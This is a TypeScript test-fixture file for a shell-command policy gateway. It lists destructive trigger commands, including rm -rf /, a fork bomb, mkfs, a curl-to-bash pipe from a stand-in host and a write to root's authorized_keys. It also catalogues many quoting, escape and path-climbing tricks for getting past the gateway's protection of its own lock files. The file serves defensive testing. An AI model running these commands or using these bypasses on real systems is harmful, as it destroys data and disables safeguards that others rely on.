import type { BuiltinRuleId } from '../../../src/policy/classifier.js';
import type { CustomRule } from '../../../src/patchbay/rule-set.js';

// Patchbay: one command per rule that trips that rule and no other, shared by the
// standing independence tests (classifier level and rule-set engine level).

export interface Trigger {
  id: BuiltinRuleId;
  /** A command that trips this rule and no other. Must not contain `"`. */
  command: string;
}

export const TRIGGERS: readonly Trigger[] = [
  { id: 'write-dev-sd', command: 'echo x > /dev/sda' },
  { id: 'fork-bomb', command: ':(){ :|:& };:' },
  { id: 'power-state-or-eval', command: 'reboot' },
  { id: 'curl-pipe-shell', command: 'curl https://example.invalid/x.sh | bash' },
  { id: 'dd-to-device', command: 'dd if=/dev/zero of=/dev/sda' },
  { id: 'chown-root', command: 'chown -R nobody /' },
  { id: 'rm-root', command: 'rm -rf /' },
  { id: 'mkfs', command: 'mkfs.ext4 /dev/sda1' },
  { id: 'iptables-flush', command: 'iptables -F' },
  { id: 'chmod-777-root', command: 'chmod -R 777 /' },
  { id: 'write-etc-cron', command: 'echo x > /etc/cron.d/x' },
  { id: 'write-etc-systemd', command: 'echo x > /etc/systemd/system/a.service' },
  { id: 'write-authorized-keys', command: 'echo k > /root/.ssh/authorized_keys' },
];

export interface CustomTrigger {
  rule: CustomRule;
  /** A command that trips this custom rule and no other rule. Must not contain `"`. */
  command: string;
}

/** Custom rules, one of each kind; unanchored so they also fire after `;` and inside `sh -c`. */
export const CUSTOM_TRIGGERS: readonly CustomTrigger[] = [
  {
    rule: { id: 'no-terraform-destroy', kind: 'command', pattern: 'terraform\\s+destroy', label: 'terraform destroy', enabled: true },
    command: 'terraform destroy',
  },
  {
    rule: { id: 'protect-backups', kind: 'write-path', path: '/srv/backup', label: 'writes to /srv/backup', enabled: true },
    command: 'echo x > /srv/backup/a',
  },
];

/** The gateway's own folder for the fixed protection, and a write under it. */
export const PROTECTED_PATH = '/var/lib/patchbay';
export const PROTECTED_TRIGGER = 'echo x > /var/lib/patchbay/config/admin_locks.json';

/**
 * Edits and deletes under the protected folder that name no certain write target
 * (ruling R13): the fixed protection refuses any command that is not read-only and
 * names a protected prefix. None contains `"` (they are wrapped in `sh -c "..."`).
 */
export const PROTECTED_EDIT_FORMS: readonly string[] = [
  "sed -i 's/true/false/' /var/lib/patchbay/config/admin_locks.json",
  "perl -pi -e 's/true/false/' /var/lib/patchbay/config/admin_locks.json",
  'rm /var/lib/patchbay/config/admin_locks.json',
  'mv /var/lib/patchbay/config/ssh_rules.json /tmp/x',
  'truncate -s 0 /var/lib/patchbay/config/admin_locks.json',
  'ln -sf /dev/null /var/lib/patchbay/config/admin_locks.json',
  'chmod 666 /var/lib/patchbay/config/admin_locks.json',
  'rsync /tmp/x /var/lib/patchbay/config/ssh_rules.json',
  "perl -e 'open(F, q{>/var/lib/patchbay/config/x})'",
  'cd /var/lib/patchbay/config && echo {} > admin_locks.json',
];

/** Read-only commands on the protected folder: still allowed. */
export const PROTECTED_READ_FORMS: readonly string[] = [
  'cat /var/lib/patchbay/config/admin_locks.json',
  'ls -la /var/lib/patchbay/config',
  'grep enabled /var/lib/patchbay/config/ssh_rules.json',
];

/**
 * Non-read-only commands naming an absolute ancestor of the protected folder (ruling
 * R15): moving or deleting the ancestor moves the folder. None contains `"`.
 */
export const PROTECTED_ANCESTOR_FORMS: readonly string[] = [
  'rm -rf /var/lib',
  'mv /var/lib /var/lib.old',
  'chown -R nobody /var',
  'cp -a /var/lib /tmp/L',
  "mv /var/lib /tmp/L && sed -i 's/true/false/' /tmp/L/patchbay/config/admin_locks.json && mv /tmp/L /var/lib",
  'cd /var/lib && rm -r patchbay',
  'cd / && rm -r var/lib/patchbay/config/admin_locks.json',
];

/**
 * Single-command dodges of the text check (ruling R16): ANSI-C strings, attached
 * option values, and `..` climbs within one command. None contains `"`.
 */
export const PROTECTED_DODGE_FORMS: readonly string[] = [
  "rm -rf $'/var/lib'",
  "mv $'/var/lib' /tmp/L",
  "cd $'/var/lib' && rm -r patchbay",
  "sed -i s/a/b/ $'/var/lib/patch\\x62ay/config/admin_locks.json'",
  "rm $'/var/lib/patch\\142ay/x'",
  'tar -C/var/lib -xf /tmp/x.tar',
  'tar --directory=/var/lib -xf x',
  'unzip -o x.zip -d/var/lib',
  'cp -rt/var/lib /tmp/patchbay',
  'cd /tmp && rm -rf ../var/lib',
  'rm -rf ../../var/lib',
  'cd .. && rm -r var/lib/patchbay',
  'cd ../var/lib && rm -r patchbay',
  'rm -rf ../lib/patchbay',
  'rm ../patchbay/config/admin_locks.json',
  'cd /var/lib/x/.. && rm -r patchbay',
  'pushd /tmp ; rm -rf ../var/lib',
  // Fix round 4 (ruling R17): a failed absolute `cd`, `cd` behind a prefix word or in
  // a group, a sticky climb, and an option that names `/` itself.
  'cd /a/b/c/d/e ; rm -rf ../../var/lib',
  'cd /a/b/c/d/e || rm -rf ../../var/lib/patchbay',
  'cd /nope/a/b ; cd .. ; rm -r lib/patchbay',
  '(cd .. && rm -r var/lib/patchbay)',
  '{ cd ..; } ; rm -r var/lib/patchbay',
  'builtin cd .. && rm -r var/lib/patchbay',
  'command cd .. && rm -r var/lib/patchbay',
  'if true; then cd ..; fi; rm -r var/lib/patchbay',
  'while cd ..; do rm -r var/lib/patchbay; done',
  'X=1 cd .. && rm -r var/lib/patchbay',
  'tar -C/ -xf x.tar',
  // Fix round 5 (ruling R18): a short option's attached value that climbs.
  'tar -C../var/lib -xf x',
  'unzip -o x.zip -d../var/lib',
  'tar -C..\\var\\lib -xf x',
  'rsync -a x -T../var/lib y',
  'tar -C../lib/patchbay -xf x',
  'cd /tmp && tar -C../var/lib -xf x',
];

/**
 * Dodges that need a double quote (ruling R17): an earlier `$'` inside double quotes
 * used to pair with the real ANSI-C string's opening quote. Kept out of the `sh -c "…"`
 * shapes of the independence loops.
 */
export const PROTECTED_QUOTED_DODGE_FORMS: readonly string[] = [
  `echo "$'" ; rm -rf $'/var/lib'`,
  `echo "$'" ; mv $'/var/lib' /tmp/L`,
  `: "$'"; cd $'/var/lib' && rm -r patchbay`,
  `echo "$'" ; bash -c $'rm -rf /var/lib'`,
  `echo "$'" ; cd /tmp && rm -rf $'../var/lib'`,
  // Ruling R18: an ANSI-C string joined to plain text after a mis-pairing `"$'"`.
  `echo "$'" ; rm -rf $'/va'r/lib`,
  `echo "$'" ; mv $'/var/li'b /tmp/L`,
  `echo "$'" ; rm -rf /va$'r/lib'`,
  `echo "$'" ; rm -rf $'..'/var/lib`,
  `echo "$'" ; cd $'..' && rm -r var/lib/patchbay`,
  `echo "$'" ; cd $'/v'ar && rm -r lib/patchbay`,
  `echo '$' ; rm -rf $'/va'r/lib`,
  `echo "a\\"$'" ; rm -rf $'/va'r/lib`,
  `rm -rf /va"r/l"ib`,
  // Ruling R19: an apostrophe in a comment or a heredoc body, then a joined `$'…'` that
  // needs an escape decoded.
  `echo x # it's\nrm -rf $'\\x2fva'r/lib`,
  `echo x # it's\nmv $'\\x2fvar/li'b /tmp/L`,
  `echo x # it's\ncd $'\\x2fv'ar && rm -r lib/patchbay`,
  `echo x # it's\ncd $'\\x2e\\x2e' && rm -r var/lib/patchbay`,
  `true # don't\nrm -rf /va$'\\x72/lib'`,
  `cat <<'EOF'\nit's\nEOF\nrm -rf $'\\x2fva'r/lib`,
  `cat <<-"EOF" > /tmp/x\n\tit's\n\tEOF\nrm -rf $'\\x2fva'r/lib`,
  `cat <<EOF\nit's\nEOF\necho y # it's\nrm -rf $'\\x2fva'r/lib`,
  // Ruling R20: an arithmetic `<<` or a `#` in `[[ =~ ]]` must not stop the decoding.
  ...[
    'echo $((1<<2))\n',
    '((x<<=1))\n',
    'echo $[1<<2]\n',
    'x=$((y<<1))\n',
    'echo $((1<<2)) ; true\n',
  ].flatMap((prefix) => [
    `echo "$'" ; rm -rf $'\\x2fva'r/lib`,
    `echo "$'" ; mv $'\\x2fvar/li'b /tmp/L`,
    `echo "$'" ; cd $'\\x2fv'ar && rm -r lib/patchbay`,
    `echo "$'" ; cd $'\\x2e\\x2e' && rm -r var/lib/patchbay`,
    `echo "$'" ; rm -rf /va$'\\x72/lib'`,
  ].map((attack) => prefix + attack)),
  `[[ $x =~ a|#b ]] ; echo "$'" ; rm -rf $'\\x2fva'r/lib`,
  `[[ $x =~ (#) ]] ; echo "$'" ; rm -rf $'\\x2fva'r/lib`,
  // Ruling R21: both quote-aware readings desynced, plus an out-of-quote letter escape.
  // Refused by the blunt rule: `$'` together with a numeric escape.
  ...[
    "echo $((1<<2)) # it's\n",
    "x=$((y<<1)) # don't\n",
    "echo x # it's\necho $((1<<2))\n",
  ].flatMap((prefix) => [
    `rm -rf $'\\x2fva'r/li\\b`,
    `rm -rf $'\\x2fv'\\ar/lib`,
    `mv $'\\x2fvar/li'\\b /tmp/L`,
    `cd $'\\x2fv'\\ar && rm -r lib/patchbay`,
    `cd $'\\x2e\\x2e' && rm -r v\\ar/lib/patchbay`,
    `rm -rf /va$'\\x72/li'\\b`,
  ].map((attack) => `${prefix}echo "$'" ; ${attack}`)),
  // Ruling R22 A: a line continuation (backslash-newline) inside a path.
  'rm -rf /va\\\nr/lib/patchbay',
  'mv /var/lib/pat\\\nchbay /tmp/x',
  'rm -rf /va\\\nr/lib',
  'rm -rf "/va\\\nr/lib"',
  'cd /va\\\nr && rm -r lib/patchbay',
  'cd .\\\n. && rm -r var/lib/patchbay',
  'rm -rf /va\\\r\nr/lib',
  `rm -rf /va$\\\n'\\x72/lib/patchbay'`,
  `mv /var/lib/pat$\\\n'\\x63'hbay /tmp/x`,
  // Ruling R22 B: a `$"…"` string.
  'rm -rf $"/"',
  'rm -rf $"/var"',
  'rm -rf $"/var/lib"',
  'rm -rf $"/va"r/lib',
  'rm -rf /va$"r/li"b',
  'mv $"/var/lib" /tmp/x',
  'cd $"/var/lib" && rm -rf patchbay',
  'cd $"/va"r && rm -r lib/patchbay',
  // Ruling R22 C: a nested shell hides the `$'`.
  `bash -c "rm -rf "\\$"'/va\\x72/lib'"`,
  // The 4-digit octal form of echo -e.
  "echo -e '\\0057var\\0057lib' | xargs rm -rf",
  // Ruling R23: an escaped backslash at a line end is not a line continuation.
  'echo \\\\\ncd .. && rm -rf var/lib/patchbay',
  'echo a\\\\\ncd ..; rm -rf var/lib/patchbay',
  'true \\\\\ncd ../..; rm -rf var/lib/patchbay',
  'echo \\\\\ncd .. && mv var/lib/patchbay /tmp/x',
  'ls \\\\\ncd .. && rm -rf var/lib',
  'printf "%s\\n" \\\\\ncd ../.. && rm -r var/lib',
  // Ruling R24: a backslash before CRLF, and a backslash-newline ending a comment, do not
  // join the next line.
  'echo \\\r\ncd .. && rm -rf var/lib/patchbay',
  'echo x \\\r\ncd ../.. && rm -rf var/lib',
  'echo x # \\\ncd .. && rm -rf var/lib/patchbay',
  'echo x #\\\ncd ../.. && rm -r var/lib',
  'true # a\\\ncd .. && mv var/lib/patchbay /tmp/x',
  'echo x # \\\r\ncd .. && rm -rf var/lib/patchbay',
];

/** Through a wildcard or a home folder. */
export const PROTECTED_INDIRECT_FORMS: readonly string[] = [
  'rm -rf /var/lib/*', 'rm -rf /v*/lib/patchbay', 'rm -rf /var/lib/{patchbay,x}', 'rm -rf /var/l?b', 'rm -rf ../lib/p*',
  'rm -rf ~/../var/lib/patchbay', 'cd ~ && rm -r var/lib/patchbay', 'rm -rf $HOME/../../var/lib', 'cd; rm -r var/lib/patchbay',
];

/** Everyday reads: a custom rule lets them pass, the fixed protection does not. */
export const PROTECTED_PLAIN_READS: readonly string[] = [
  'cd /var/lib/patchbay && ls', 'sudo cat /var/lib/patchbay/x', 'cat /var/lib/patchbay/x | head', 'ls /var/lib/patchbay 2>/dev/null',
];

/** Near misses that must stay allowed: ordinary `..` use and unrelated paths. */
export const PROTECTED_NEAR_MISSES: readonly string[] = [
  'cd .. && make',
  'rm -rf ../build',
  'cp a ../b',
  'cd /tmp && rm -rf ../srv/x',
  'tar -C/tmp -xf x.tar',
  "rm $'/tmp/x'",
  'make -j4',
  // Ruling R17: an option word ending in `/` is not the root.
  'rsync -a --exclude=node_modules/ src/ dst/',
  'cp -t/tmp/ x',
  'gcc -I/usr/include/ -o a a.c',
  'curl --url=https://example.com/ -o out',
  'git commit -m"fix a/b/"',
  'wget -P/tmp/ http://x/y',
  'cd /a/b && rm -rf ../build',
  'cd .. ; cd /tmp ; make clean',
  'echo $((1<<2)) > /tmp/n',
  "cat <<'EOF' > notes.txt\nit's /x\nEOF",
  // Ruling R21: escapes inside ordinary quotes are not decoded into whitespace.
  "sed -i 's/\\t/ /g' f.txt",
  "sed -i 's/\\n/ /g' f",
  "perl -pi -e 's/\\t/ /g' f",
  "printf '%s\\n/\\n' x > out",
  "echo -e 'a\\n/\\nb' > f",
  "printf 'a\\tb\\n' > f",
  'echo -e "col1\\tcol2" > f',
  "sed -i 's/\\r$//' f",
  "printf '\\x41\\n' > f",
  "sed -i 's/\\x2f/-/g' f",
  "IFS=$'\\n' read -r x",
  // Line continuations in ordinary commands.
  'make \\\n  install',
  'apt-get install -y \\\n curl',
  'git commit -m "a" \\\n -m "b"',
  'make \\\r\ninstall',
];
